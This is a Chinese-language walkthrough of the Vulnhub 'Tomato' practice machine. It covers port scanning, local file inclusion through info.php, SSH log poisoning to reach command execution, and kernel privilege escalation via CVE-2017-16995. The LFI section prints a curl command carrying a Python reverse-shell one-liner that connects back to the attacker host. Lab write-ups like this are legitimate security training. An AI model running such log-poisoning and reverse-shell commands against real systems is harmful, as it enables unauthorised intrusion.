
## 靶机描述

这是一台中级偏高级的靶机。我们的目标是获取 root 级别的 flag 并且取得 root 权限。

![des](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125201043159.png)


## 信息收集

1. 端口扫描

```txt
# Nmap 7.99 scan initiated Fri Nov 20 16:08:57 2026 as: /usr/lib/nmap/nmap --min-rate 10000 -p- -oA nmapscan/TCPS 192.168.1.26
Nmap scan report for 192.168.1.26
Host is up (0.00064s latency).
Not shown: 65531 closed tcp ports (reset)
PORT     STATE SERVICE
21/tcp   open  ftp
80/tcp   open  http
2211/tcp open  emwin
8888/tcp open  sun-answerbook
MAC Address: 00:0C:29:A7:3F:C5 (VMware)

# Nmap done at Fri Nov 20 16:09:01 2026 -- 1 IP address (1 host up) scanned in 4.00 seconds
```

靶机开放了 21，80，2211，8888 这几个端口。一般来说，21 和 80 端口更容易让我们获得立足点。我们先从这两个端口入手。

2. 详细端口扫描

2211 端口开放了 ssh 服务。8888 端口显示了一个基于 http 协议的鉴权功能。其余的并没有我们很感兴趣的信息。

```
# Nmap 7.99 scan initiated Fri Nov 20 16:10:46 2026 as: /usr/lib/nmap/nmap -sT -sV -O -sC -p21,80,2211,8888 -oA nmapscan/details 192.168.1.26
Nmap scan report for 192.168.1.26
Host is up (0.00080s latency).

PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Tomato
|_http-server-header: Apache/2.4.18 (Ubuntu)
2211/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d2:53:0a:91:8c:f1:a6:10:11:0d:9e:0f:22:f8:49:8e (RSA)
|   256 b3:12:60:32:48:28:eb:ac:80:de:17:d7:96:77:6e:2f (ECDSA)
|_  256 36:6f:52:ad:fe:f7:92:3e:a2:51:0f:73:06:8d:80:13 (ED25519)
8888/tcp open  http    nginx 1.10.3 (Ubuntu)
|_http-server-header: nginx/1.10.3 (Ubuntu)
| http-auth: 
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=Private Property
|_http-title: 401 Authorization Required
MAC Address: 00:0C:29:A7:3F:C5 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.14, Linux 3.8 - 3.16
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Nov 20 16:10:58 2026 -- 1 IP address (1 host up) scanned in 11.45 seconds
```

3. 漏洞脚本扫描

漏洞脚本扫描，没有给我们展示很感兴趣的信息。

```
# Nmap 7.99 scan initiated Fri Nov 20 16:11:56 2026 as: /usr/lib/nmap/nmap --script=vuln -oA nmapscan/vulns 192.168.1.26
Nmap scan report for 192.168.1.26
Host is up (0.00026s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE
21/tcp   open  ftp
80/tcp   open  http
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-slowloris-check: 
|   VULNERABLE:
|   Slowloris DOS attack
|     State: LIKELY VULNERABLE
|     IDs:  CVE:CVE-2007-6750
|       Slowloris tries to keep many connections to the target web server open and hold
|       them open as long as possible.  It accomplishes this by opening connections to
|       the target web server and sending a partial request. By doing so, it starves
|       the http server's resources causing Denial Of Service.
|       
|     Disclosure date: 2009-09-17
|     References:
|       http://ha.ckers.org/slowloris/
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-6750
8888/tcp open  sun-answerbook
MAC Address: 00:0C:29:A7:3F:C5 (VMware)

# Nmap done at Fri Nov 20 16:17:18 2026 -- 1 IP address (1 host up) scanned in 321.74 seconds
```


## WEB 渗透

通过 gobuster 扫描工具，我们发现了 /antibot_image/antibots/ 这个目录。

![p1](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125204827040.png)

在这个目录下面，我们发现了 info.php 这个文件。这个文件中泄露了 phpinfo 函数的信息。

![p2](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125205145282.png)

通过查看网页注释，我们发现了界面的提示。界面提示我们。当前路径，存在文件包含漏洞。通过上面 phpinfo 的信息，我发现 allow_url_open 选项设置为 On，但是 allow_url_include 选项设置是 off。这个配置告诉我们要采取本地文件保护的攻击方式。 

![p3](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125205335876.png)

![p4](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125205532350.png)

虽然，本地文件包含并不能够直接让我们获得立足点，但是如果我们能够写入 php 代码到日志中，那么通过这个 LFI 漏洞，我们能使服务器解析我们的 php 代码继而执行命令。这样，我们就能获得一个入口点。

### LFI 构造 RCE

为了找到所有服务器上，能够读取的文件，我们使用 ffuf 工具搭配 autoword 词典中 file_include_linux 字典。测试所有可以被 LFI 漏洞读取的文件。

```shell
 ffuf -u http://192.168.1.26/antibot_image/antibots/info.php?image=FUZZ -w file_inclusion_linux.txt -fw 4109
```

在测试过程中，我们发现大部分文件请求失败，返回的都是 4109 字。因此，我们配置 fw 参数，过滤掉返回 4109 的结果。这不是骂人哦！

![p5](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125210312527.png)

测试过程中，我们读取到了 sun-answerbook 入口的凭证 nginx。

![p6](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125210853296.png)

我使用 auth.log 这个文件作为切入点。
由于在终端中，输入特殊字符比较困难。我们使用 config 文件来实现这一攻击过程。使用 Google 搜索，参考 stackoverflow 的配置。

![p7](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125214649100.png)

我们配置如下

![p8](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125214730077.png)

![p9](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125214852643.png)

构造一个错误的用户，污染 auth.log 文件。为了尝试是否写入成功，我们尝试读取一下我们的小马。

```shell
curl -s http://192.168.1.26/antibot_image/antibots/info.php?image=/var/log/auth.log -X POST -d 'cmd=id'
```

![p10](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125215158978.png)

![p11](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125215306145.png)

我们可以看到我们的 id 命令成功执行了。接下来我们要构造我们的反弹 shell。在 KALI 配置 5566 端口的监听。

```shell
curl -s http://192.168.1.26/antibot_image/antibots/info.php?image=/var/log/auth.log -X POST -d 'cmd=python3 -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"192.168.1.20\",5566));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"sh\")"'
```

![p12](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125215223158.png)

我们成功拿到了反弹 shell。

![p13](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125215445451.png)



## 内核提权获得 root 权限

![p14](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125215559670.png)

我们在立足点处下载 KALI 的 linux-exploit-suggest.sh 脚本。我们给予其执行的权限。脚本给出了许多可以尝试的利用点。

![p15](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125215855320.png)

![p16](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125220108006.png)

其中，CVE-2017-16995 这个漏洞经过我们的尝试，成功让我们获得了 root 权限。

![p17](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125220233228.png)

![p18](../vulnhubScreenShot/Vulnhub%20tomato%20靶机渗透实战/IMG-20261125220251670.png)



## 总结

这是一台中级往上难度的靶机。整体攻击的侧重点依旧是 80 页面暴露出来的攻击面。通过 LFI 漏洞配置 ssh 日志文件污染，我们成功获得了 www-data 用户的立足点。通过老系统版本的内核，我们利用内核漏洞获得 root 权限，最终拿下靶机。